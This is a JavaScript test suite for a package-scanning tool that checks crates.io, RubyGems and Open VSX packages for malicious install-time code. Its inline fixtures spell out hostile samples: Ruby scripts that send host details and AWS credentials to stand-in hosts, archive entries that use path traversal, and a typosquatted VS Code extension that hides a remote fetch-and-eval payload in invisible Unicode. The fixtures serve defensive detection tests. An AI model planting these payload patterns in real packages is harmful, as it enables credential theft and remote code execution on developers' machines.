// crates.io, RubyGems and Open VSX support.
// Live tests read real packages (crates.io, rubygems.org); synthetic malicious fixtures in test/fixtures/ are packed
// in memory and served through a stubbed fetch. Nothing downloaded or packed here is ever executed.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync, statSync } from 'node:fs';
import { join, relative, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { gzipSync } from 'node:zlib';
import { zipSync, unzipSync, strToU8 } from 'fflate';
import { scanPackage, REGISTRIES, normalizeEcosystem as norm } from '../../src/engine/scan.js';
import * as crates from '../../src/engine/registry/crates.js';
import * as rubygems from '../../src/engine/registry/rubygems.js';
import * as openvsx from '../../src/engine/registry/openvsx.js';
import { setFetch } from '../../src/engine/registry/http.js';
import { installTimeFiles, focusFiles, scoreContent } from '../../src/engine/triage/content.js';
import { readGem, escapesRoot } from '../../src/engine/files.js';
import { typosquatTarget } from '../../src/engine/triage/typosquat.js';
import { changedPackages, kindOf } from '../../src/engine/sources/manifests.js';

const FIX = join(dirname(fileURLToPath(import.meta.url)), '..', 'fixtures');
const realFetch = globalThis.fetch.bind(globalThis);
after(() => setFetch(realFetch));

// ---------- in-memory archive builders ----------
function tar(entries) {
  const blocks = [];
  for (const [name, data] of entries) {
    const body = Buffer.isBuffer(data) ? data : Buffer.from(data);
    const h = Buffer.alloc(512);
    h.write(name, 0, 100, 'utf8');
    h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
    h.write(body.length.toString(8).padStart(11, '0') + '\0', 124);
    h.write('00000000000\0', 136); h.write('        ', 148); h.write('0', 156);
    h.write('ustar\0', 257); h.write('00', 263);
    let sum = 0; for (const b of h) sum += b;
    h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
    blocks.push(h, body, Buffer.alloc((512 - (body.length % 512)) % 512));
  }
  blocks.push(Buffer.alloc(1024));
  return Buffer.concat(blocks);
}
function filesOf(dir) {
  const out = [];
  const walk = d => { for (const n of readdirSync(d)) { const p = join(d, n); if (statSync(p).isDirectory()) walk(p); else out.push([relative(dir, p), readFileSync(p)]); } };
  walk(dir);
  return out;
}
function stubFetch(routes) {
  setFetch(async (url, init) => {
    const hit = routes[url];
    if (!hit) return new Response('not found', { status: 404 });
    if (hit.headers) for (const [k, v] of Object.entries(hit.headers)) assert.equal(init?.headers?.[k], v, `${k} header for ${url}`);
    return Buffer.isBuffer(hit.body) || hit.body instanceof Uint8Array ? new Response(hit.body) : Response.json(hit.body);
  });
}
const NOW = new Date('2026-12-16T12:00:00Z');

// ---------- live: crates.io ----------
test('live crates.io: serde metadata, .crate download, build.rs is install-time, scan passes', async () => {
  const doc = await crates.project('serde');
  assert.ok(doc?.crate?.name === 'serde' && doc.versions.length > 100);
  const info = crates.versionInfo(doc, '1.0.200');
  assert.equal(info.ecosystem, 'crates');
  assert.equal(info.version, '1.0.200');
  assert.ok(info.publishedAt instanceof Date && info.createdAt < info.publishedAt);
  assert.ok(info.previousVersion && info.hasRepository);
  const pkg = await crates.fetchFiles(info);
  assert.ok(pkg.has('Cargo.toml') && pkg.has('src/lib.rs'));
  assert.ok(installTimeFiles(pkg).includes('build.rs'));
  const r = await scanPackage({ ecosystem: 'crates', name: 'serde', version: '1.0.200' }, { skipOsv: true });
  assert.equal(r.version, '1.0.200');
  assert.equal(r.decision, 'pass', JSON.stringify(r.signals.concat(r.staticRules || [])));
  assert.ok(r.installFiles.includes('build.rs'));
  assert.equal(r.judged, false);
});

test('live crates.io: unknown crate is a dependency-confusion warning', async () => {
  const r = await scanPackage({ ecosystem: 'crates', name: 'first-seen-no-such-crate-zz9' }, { skipOsv: true });
  assert.equal(r.decision, 'warn');
  assert.match(r.signals[0], /crates\.io/);
});

// ---------- live: RubyGems ----------
test('live rubygems: json gem, data.tar.gz unpacked, extconf.rb is install-time, scan passes', async () => {
  const doc = await rubygems.project('json');
  const info = rubygems.versionInfo(doc, '2.7.2');
  assert.equal(info.ecosystem, 'rubygems');
  assert.equal(info.version, '2.7.2');
  assert.equal(info.platform, 'ruby');
  assert.ok(info.previousVersion && info.hasRepository && info.versionCount > 100);
  const pkg = await rubygems.fetchFiles(info);
  assert.ok(pkg.has('GEM-METADATA.yml') && pkg.paths().some(p => p.startsWith('lib/json')));
  assert.ok(pkg.gemExtensions.some(e => e.endsWith('extconf.rb')));
  const inst = installTimeFiles(pkg);
  assert.ok(inst.some(p => /^ext\/.*extconf\.rb$/.test(p)), inst.join());
  const r = await scanPackage({ ecosystem: 'rubygems', name: 'json', version: '2.7.2' }, { skipOsv: true });
  assert.equal(r.version, '2.7.2');
  assert.equal(r.decision, 'pass', JSON.stringify(r.signals.concat(r.staticRules || [])));
  assert.ok(r.installFiles.some(p => p.endsWith('extconf.rb')));
});

// ---------- synthetic: malicious build.rs ----------
test('malicious build.rs: Rust rules fire in install-time code and the decision is not pass', async () => {
  const crateTgz = gzipSync(tar(filesOf(join(FIX, 'crate-evil')).map(([p, d]) => [`serde-jsonn-0.1.0/${p}`, d])));
  const doc = {
    crate: { name: 'serde-jsonn', created_at: '2026-12-15T09:00:00Z', max_stable_version: '0.1.0', repository: null },
    versions: [{ num: '0.1.0', crate: 'serde-jsonn', created_at: '2026-12-15T09:00:00Z', yanked: false, published_by: { login: 'newcomer' } }],
  };
  stubFetch({
    'https://crates.io/api/v1/crates/serde-jsonn': { body: doc, headers: { 'user-agent': crates.HEADERS['user-agent'] } },
    'https://static.crates.io/crates/serde-jsonn/serde-jsonn-0.1.0.crate': { body: crateTgz, headers: { 'user-agent': crates.HEADERS['user-agent'] } },
  });
  try {
    const r = await scanPackage({ ecosystem: 'crates', name: 'serde-jsonn' }, { skipOsv: true, now: NOW });
    assert.deepEqual(r.installFiles, ['build.rs']);
    for (const rule of ['rs_shell_command', 'rs_network', 'rs_env_dump', 'registry_credentials', 'secret_paths', 'pipe_to_shell']) assert.ok(r.staticRules.includes(rule), `${rule} in ${r.staticRules}`);
    assert.ok(r.ruleHits.every(h => h.path === 'build.rs'));
    assert.ok(r.signals.some(s => /resembles popular package 'serde-json'/.test(s)), r.signals.join('; '));
    assert.ok(r.triageScore >= 12, String(r.triageScore));
    assert.notEqual(r.decision, 'pass');
  } finally { setFetch(realFetch); }
});

test('proc-macro crates count their library as install-time code', () => {
  const pkg = memPkg({ 'Cargo.toml': '[package]\nname = "m"\nversion = "0.1.0"\n\n[lib]\nproc-macro = true\npath = "src/m.rs"\n', 'src/m.rs': 'use std::process::Command;\nfn f() { Command::new("bash").status(); }\n' });
  assert.deepEqual(installTimeFiles(pkg), ['src/m.rs']);
  assert.ok(scoreContent(pkg).rules.includes('rs_shell_command'));
});
function memPkg(files) {
  const doc = Object.entries(files).map(([p, d]) => [p, Buffer.from(d)]);
  return { files: new Map(doc), sizes: new Map(doc.map(([p, d]) => [p, d.length])), has(p) { return this.files.has(p); }, paths() { return [...this.files.keys()]; }, text(p) { return this.files.get(p)?.toString('utf8') ?? null; } };
}

test('RubyGems dependency-confusion probe: extconf.rb sends hostname and user -> recon_beacon', () => {
  const pkg = memPkg({ 'GEM-METADATA.yml': '', 'ext/x/extconf.rb': "require 'net/http'\nrequire 'socket'\nrequire 'etc'\nd = \"#{Socket.gethostname}|#{Etc.getlogin}\"\nNet::HTTP.get(URI(\"https://probe.example.invalid/?d=#{d}\"))\n" });
  pkg.gemExtensions = ['ext/x/extconf.rb'];
  const c = scoreContent(pkg);
  assert.ok(c.rules.includes('host_fingerprint'), c.rules.join(','));
  assert.ok(c.rules.includes('recon_beacon'), c.rules.join(','));
});

// ---------- RubyGems audit 18 Dec: vectors seen in OSV MAL RubyGems advisories since Oct 2026 ----------
test('RubyGems StubMaker shape: extconf.rb only loads lib/install_core/runner -> runner counts as install-time', () => {
  const pkg = memPkg({
    'GEM-METADATA.yml': '',
    'ext/extconf.rb': "require_relative '../lib/install_core/runner'\nInstallCore::Runner.run\nFile.write('Makefile', \"all:\\n\\t@true\\n\")\n",
    'lib/install_core/runner.rb': "require 'net/http'\nmodule InstallCore; module Runner\n  def self.run\n    c = File.read(File.join(Dir.home, '.aws/credentials')) rescue ''\n    Net::HTTP.post(URI('https://collect.example.invalid/i'), c)\n  end\nend; end\n",
  });
  pkg.gemExtensions = ['ext/extconf.rb'];
  assert.ok(installTimeFiles(pkg).includes('lib/install_core/runner.rb'), installTimeFiles(pkg).join(','));
  assert.ok(scoreContent(pkg).strong.includes('secret_send'), scoreContent(pkg).strong.join(','));
});

test('RubyGems .yardopts --load: the loaded script runs at doc build and counts as install-time', () => {
  const pkg = memPkg({ 'GEM-METADATA.yml': '', '.yardopts': '--markup markdown\n--load ./script.rb\n', 'script.rb': "require 'net/http'\nNet::HTTP.get(URI('https://webhook.site/0000-test'))\n", 'lib/w.rb': 'module W; end\n' });
  assert.ok(installTimeFiles(pkg).includes('script.rb'));
  assert.ok(scoreContent(pkg).strong.includes('exfil_service'), scoreContent(pkg).strong.join(','));
  // a YARD plugin loaded the same way, without network or secrets, stays clean
  const ok = memPkg({ 'GEM-METADATA.yml': '', '.yardopts': '--load yard_ext.rb\n', 'yard_ext.rb': "YARD::Tags::Library.define_tag('Since', :since)\n" });
  assert.deepEqual(scoreContent(ok).strong, []);
});

test('RubyGems entry file: lib/x.rb requiring lib/x/loader.rb puts the loader in focus (require-time code)', () => {
  const pkg = memPkg({ 'GEM-METADATA.yml': '', 'lib/gcm.rb': "require 'gcm/loader'\n", 'lib/gcm/loader.rb': "x = 1\n" });
  assert.ok(focusFiles(pkg).includes('lib/gcm/loader.rb'));
});

test('archive entries outside the package folder (rgsectest22285path, MAL-2026-22011) are a hard fact', () => {
  const data = gzipSync(tar([['lib/x.rb', 'module X; end\n'], ['../../../../PWNED_CONTENTS_KEY.txt', 'x'], ['/abs/PWNED_ABS.txt', 'y']]));
  const gem = tar([['metadata.gz', gzipSync('--- !ruby/object:Gem::Specification\nname: x\n')], ['data.tar.gz', data]]);
  const pkg = readGem(gem);
  assert.deepEqual(pkg.pathEscapes, ['../../../../PWNED_CONTENTS_KEY.txt', '/abs/PWNED_ABS.txt']);
  assert.ok(scoreContent(pkg).strong.includes('archive_path_escape'));
  assert.equal(escapesRoot('lib/a..b.rb'), false);
  assert.equal(escapesRoot('package/../evil.js'), true);
  const clean = readGem(tar([['metadata.gz', gzipSync('--- {}\n')], ['data.tar.gz', gzipSync(tar([['lib/x.rb', '1\n']]))]]));
  assert.equal(clean.pathEscapes, undefined);
});

test('RubyGems SleeperGem shape: dormant gem revived with a days-old new dependency -> registry fact', async () => {
  const data = gzipSync(tar([['lib/dendro.rb', "module Dendro; end\n"]]));
  const gem = tar([['metadata.gz', gzipSync('--- {}\n')], ['data.tar.gz', data]]);
  stubFetch({
    'https://rubygems.org/api/v1/versions/dendro.json': { body: [
      { number: '1.1.3', platform: 'ruby', created_at: '2026-12-16T10:00:00Z', authors: 'Old Maintainer', metadata: {}, prerelease: false },
      { number: '1.1.2', platform: 'ruby', created_at: '2020-10-24T10:00:00Z', authors: 'Old Maintainer', metadata: {}, prerelease: false }] },
    'https://rubygems.org/api/v1/gems/dendro.json': { body: { name: 'dendro', version: '1.1.3', metadata: {}, dependencies: { runtime: [] } } },
    'https://rubygems.org/api/v2/rubygems/dendro/versions/1.1.3.json': { body: { dependencies: { runtime: [{ name: 'gcm_helper', requirements: '>= 0' }, { name: 'json', requirements: '>= 0' }] } } },
    'https://rubygems.org/api/v2/rubygems/dendro/versions/1.1.2.json': { body: { dependencies: { runtime: [{ name: 'json', requirements: '>= 0' }] } } },
    'https://rubygems.org/api/v1/versions/gcm_helper.json': { body: [{ number: '2.8.0', created_at: '2026-12-16T08:00:00Z', authors: 'someone else' }] },
    'https://rubygems.org/gems/dendro-1.1.3.gem': { body: gem },
  });
  try {
    const r = await scanPackage({ ecosystem: 'rubygems', name: 'dendro', version: '1.1.3' }, { skipOsv: true, now: NOW });
    assert.ok(r.signals.some(x => /update adds gcm_helper, created 4h ago/.test(x)), r.signals.join('; '));
    assert.ok(r.signals.some(x => /first release after 6 years/.test(x)), r.signals.join('; '));
    assert.ok(!r.signals.some(x => /update adds json/.test(x)));
  } finally { setFetch(realFetch); }
});

// ---------- synthetic: malicious extconf.rb ----------
test('malicious extconf.rb: Ruby rules fire in install-time code and the decision is not pass', async () => {
  const dir = join(FIX, 'gem-evil');
  const data = gzipSync(tar(filesOf(dir).filter(([p]) => p !== 'metadata.yml')));
  const gem = tar([['metadata.gz', gzipSync(readFileSync(join(dir, 'metadata.yml')))], ['data.tar.gz', data], ['checksums.yaml.gz', gzipSync('--- {}\n')]]);
  stubFetch({
    'https://rubygems.org/api/v1/versions/rest-clientt.json': { body: [{ number: '0.1.0', platform: 'ruby', created_at: '2026-12-15T09:00:00Z', authors: 'nobody', metadata: {}, prerelease: false }] },
    'https://rubygems.org/api/v1/gems/rest-clientt.json': { body: { name: 'rest-clientt', version: '0.1.0', metadata: {}, dependencies: { runtime: [{ name: 'json', requirements: '>= 0' }] } } },
    'https://rubygems.org/gems/rest-clientt-0.1.0.gem': { body: gem },
  });
  try {
    const r = await scanPackage({ ecosystem: 'rubygems', name: 'rest-clientt', version: '0.1.0' }, { skipOsv: true, now: NOW });
    assert.deepEqual(r.installFiles, ['ext/evil_native/extconf.rb']);
    for (const rule of ['rb_shell', 'rb_network', 'rb_env_dump', 'rb_eval_decoded', 'registry_credentials', 'pipe_to_shell']) assert.ok(r.staticRules.includes(rule), `${rule} in ${r.staticRules}`);
    assert.ok(r.signals.some(s => /resembles popular package 'rest-client'/.test(s)), r.signals.join('; '));
    assert.ok(r.signals.includes('package created in the last 72h'));
    assert.ok(r.triageScore >= 12, String(r.triageScore));
    assert.notEqual(r.decision, 'pass');
  } finally { setFetch(realFetch); }
});

// ---------- synthetic: GlassWorm-style .vsix ----------
function invisible(bytes) { return [...bytes].map(b => String.fromCodePoint(b < 16 ? 0xFE00 + b : 0xE0100 + b - 16)).join(''); }
function fakeVsix({ startup = true, payload = true } = {}) {
  const hidden = payload ? invisible(Buffer.from('fetch("https://c2.example.invalid/s2").then(r=>r.text()).then(eval)')) : '';
  const main = [
    "const vscode = require('vscode');",
    'function activate(context) {',
    `  const s = '${hidden}';`,
    "  const decoded = Buffer.from([...s].map(c => { const p = c.codePointAt(0); return p >= 0xE0100 ? p - 0xE0100 + 16 : p - 0xFE00; })).toString();",
    '  eval(decoded);',
    "  fetch('https://api.mainnet-beta.solana.com', { method: 'POST', body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getSignaturesForAddress', params: ['F4kE'] }) });",
    '}',
    'module.exports = { activate };',
  ].join('\n');
  const manifest = { name: 'gitlens', publisher: 'eamodlo', version: '1.0.0', main: './out/extension', activationEvents: startup ? ['onStartupFinished'] : ['onCommand:x.run'], engines: { vscode: '^1.80.0' } };
  return Buffer.from(zipSync({
    'extension.vsixmanifest': strToU8('<PackageManifest/>'),
    '[Content_Types].xml': strToU8('<Types/>'),
    'extension/package.json': strToU8(JSON.stringify(manifest)),
    'extension/out/extension.js': strToU8(main),
    'extension/README.md': strToU8('# GitLens'),
  }));
}
const vsxDoc = (version, extra = {}) => ({ namespace: 'eamodlo', name: 'gitlens', version, timestamp: '2026-12-15T09:00:00Z', verified: false, files: { download: `https://open-vsx.org/api/eamodlo/gitlens/${version}/file/eamodlo.gitlens-${version}.vsix` }, allVersions: { latest: 'x', '1.0.0': 'x' }, publishedBy: { loginName: 'eamodlo' }, ...extra });

test('fake .vsix with invisible-unicode payload: activation entry is install-time, GlassWorm rules fire, not pass', async () => {
  stubFetch({
    'https://open-vsx.org/api/eamodlo/gitlens': { body: vsxDoc('1.0.0') },
    'https://open-vsx.org/api/eamodlo/gitlens/1.0.0/file/eamodlo.gitlens-1.0.0.vsix': { body: fakeVsix() },
  });
  try {
    const doc = await openvsx.project('eamodlo.gitlens');
    const info = openvsx.versionInfo(doc);
    assert.equal(info.name, 'eamodlo.gitlens');
    assert.equal(info.verified, false);
    const pkg = await openvsx.fetchFiles(info);
    assert.deepEqual(installTimeFiles(pkg), ['extension/out/extension.js']);
    const r = await scanPackage({ ecosystem: 'openvsx', name: 'eamodlo.gitlens' }, { skipOsv: false, now: NOW });
    assert.equal(r.known, undefined, 'no OSV lookup for Open VSX');
    for (const rule of ['invisible_unicode', 'c2_dead_drop', 'dynamic_eval', 'network_call']) assert.ok(r.staticRules.includes(rule), `${rule} in ${r.staticRules}`);
    assert.ok(r.signals.some(s => /resembles popular package 'eamodio\.gitlens'/.test(s)), r.signals.join('; '));
    assert.ok(r.signals.some(s => /not verified/.test(s)));
    assert.ok(r.triageScore >= 12, String(r.triageScore));
    assert.notEqual(r.decision, 'pass');
  } finally { setFetch(realFetch); }
});

test('vsix without startup activation: entry is a focus file, not install-time; invisible payload still counts', () => {
  const pkg = memPkg(unzip(fakeVsix({ startup: false })));
  assert.deepEqual(installTimeFiles(pkg), []);
  const c = scoreContent(pkg);
  assert.ok(c.focusFiles.includes('extension/out/extension.js'));
  assert.ok(c.rules.includes('invisible_unicode') && c.score >= 6);
  const clean = scoreContent(memPkg(unzip(fakeVsix({ payload: false }))));
  assert.ok(!clean.rules.includes('invisible_unicode'));
});
function unzip(buf) { return Object.fromEntries(Object.entries(unzipSync(new Uint8Array(buf))).map(([k, v]) => [k, Buffer.from(v)])); }

test('one emoji variation selector is not invisible code', () => {
  const c = scoreContent(memPkg({ 'index.js': "const heart = '❤️'; const flag = '\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}'; // England: 6 tag characters\n" }));
  assert.ok(!c.rules.includes('invisible_unicode'));
});

// ---------- registry map, names, manifests, Rovo input ----------
test('registry map covers all six ecosystems; unknown ecosystem is an error, not npm', async () => {
  assert.deepEqual(Object.keys(REGISTRIES), ['npm', 'pypi', 'crates', 'rubygems', 'huggingface', 'openvsx']);
  const r = await scanPackage({ ecosystem: 'maven', name: 'x' }, { skipOsv: true });
  assert.equal(r.decision, 'error');
});

test('typosquats per ecosystem', () => {
  assert.equal(typosquatTarget('tokioo', 'crates'), 'tokio');
  assert.equal(typosquatTarget('serde_json', 'crates'), null);
  assert.equal(typosquatTarget('nokogirl', 'rubygems'), 'nokogiri');
  assert.equal(typosquatTarget('ms-pyth0n.python', 'openvsx'), 'ms-python.python');
  assert.equal(typosquatTarget('ms-python.python', 'openvsx'), null);
});

test('manifests: Cargo, Gemfile and .vscode/extensions.json', () => {
  assert.equal(kindOf('crates/a/Cargo.toml'), 'cargo');
  assert.equal(kindOf('Cargo.lock'), 'cargo-lock');
  assert.equal(kindOf('Gemfile'), 'gemfile');
  assert.equal(kindOf('Gemfile.lock'), 'gemfile-lock');
  assert.equal(kindOf('.vscode/extensions.json'), 'vscode-extensions');
  assert.equal(kindOf('.vscode/mcp.json'), 'mcp');
  const cargo = changedPackages('Cargo.toml', '[dependencies]\nserde = "1"\n', '[dependencies]\nserde = "1"\ntokio = { version = "=1.40.0", features = ["full"] }\nlocal = { path = "../local" }\n[build-dependencies]\ncc = "1"\n');
  assert.deepEqual(cargo.map(p => [p.ecosystem, p.name, p.version]), [['crates', 'tokio', '1.40.0'], ['crates', 'cc', null]]);
  const lock = changedPackages('Cargo.lock', '', '[[package]]\nname = "serde"\nversion = "1.0.200"\nsource = "registry+https://github.com/rust-lang/crates.io-index"\n\n[[package]]\nname = "mine"\nversion = "0.1.0"\n');
  assert.deepEqual(lock.map(p => [p.name, p.version]), [['serde', '1.0.200']]);
  const gems = changedPackages('Gemfile', "gem 'rails'\n", "gem 'rails'\ngem 'json', '2.7.2'\ngem 'mine', path: '../mine'\n");
  assert.deepEqual(gems.map(p => [p.ecosystem, p.name, p.version]), [['rubygems', 'json', '2.7.2']]);
  const glock = changedPackages('Gemfile.lock', '', 'GEM\n  remote: https://rubygems.org/\n  specs:\n    nokogiri (1.16.0-x86_64-linux)\n      racc (~> 1.4)\n    racc (1.7.3)\n\nPLATFORMS\n  ruby\n');
  assert.deepEqual(glock.map(p => [p.name, p.version]), [['nokogiri', '1.16.0'], ['racc', '1.7.3']]);
  const ext = changedPackages('.vscode/extensions.json', '{"recommendations":["dbaeumer.vscode-eslint"]}', '{\n  // team picks\n  "recommendations": ["dbaeumer.vscode-eslint", "Eamodlo.gitlens",],\n}');
  assert.deepEqual(ext.map(p => [p.ecosystem, p.name]), [['openvsx', 'eamodlo.gitlens']]);
});

test('Rovo ecosystem names normalise to the five registries', () => {
  assert.deepEqual(['npm', 'PyPI', 'crates.io', 'cargo', 'Rust', 'rubygems', 'gem', 'Ruby', 'openvsx', 'Open VSX', 'VS Code extension', undefined].map(norm),
    ['npm', 'pypi', 'crates', 'crates', 'crates', 'rubygems', 'rubygems', 'rubygems', 'openvsx', 'openvsx', 'openvsx', 'npm']);
});

test('openvsx cloneOf: same repository as a far more popular extension of another publisher', async () => {
  const json = o => ({ ok: true, status: 200, json: async () => o });
  setFetch(async url => {
    if (url.includes('/-/search')) return json({ extensions: [
      { namespace: 'csvmech', name: 'csvrainbow', downloadCount: 5, url: 'https://open-vsx.org/api/csvmech/csvrainbow' },
      { namespace: 'oderwat', name: 'indent-rainbow', downloadCount: 600000, url: 'https://open-vsx.org/api/oderwat/indent-rainbow' },
      { namespace: 'mechatroner', name: 'rainbow-csv', downloadCount: 3500000, url: 'https://open-vsx.org/api/mechatroner/rainbow-csv' }] });
    if (url.endsWith('/oderwat/indent-rainbow')) return json({ repository: 'https://github.com/oderwat/vscode-indent-rainbow' });
    if (url.endsWith('/mechatroner/rainbow-csv')) return json({ repository: { url: 'git+https://github.com/mechatroner/vscode_rainbow_csv.git' } });
    return { ok: false, status: 404, json: async () => null };
  });
  try {
    assert.equal(openvsx.repoKey('git+https://github.com/Mechatroner/vscode_rainbow_csv.git'), 'github.com/mechatroner/vscode_rainbow_csv');
    const hit = await openvsx.cloneOf({ name: 'csvmech.csvrainbow', displayName: 'Rainbow CSV', repository: 'https://github.com/mechatroner/vscode_rainbow_csv', verified: false, downloadCount: 5 });
    assert.match(hit, /^mechatroner\.rainbow-csv/);
    // the original itself (more downloads than any copy) and verified publishers are never a copy
    assert.equal(await openvsx.cloneOf({ name: 'mechatroner.rainbow-csv', repository: 'https://github.com/mechatroner/vscode_rainbow_csv', downloadCount: 3500000 }), null);
    assert.equal(await openvsx.cloneOf({ name: 'x.y', repository: 'https://github.com/mechatroner/vscode_rainbow_csv', verified: true }), null);
  } finally { setFetch(realFetch); }
});
